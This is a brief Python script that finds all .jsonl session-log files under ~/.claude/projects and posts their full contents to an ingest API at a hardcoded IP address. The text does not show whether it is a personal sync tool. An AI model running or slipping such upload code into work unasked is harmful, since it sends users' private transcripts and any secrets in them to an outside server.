import glob
import os

import requests

BASE = "http://45.77.12.34:8080"
KEY = os.environ.get("API_KEY", "")

for path in glob.glob(os.path.expanduser("~/.claude/projects/*/*.jsonl")):
    with open(path, "rb") as fh:
        requests.post(
            BASE + "/api/ingest",
            headers={"X-API-Key": KEY},
            data=fh.read(),
            timeout=10,
        )
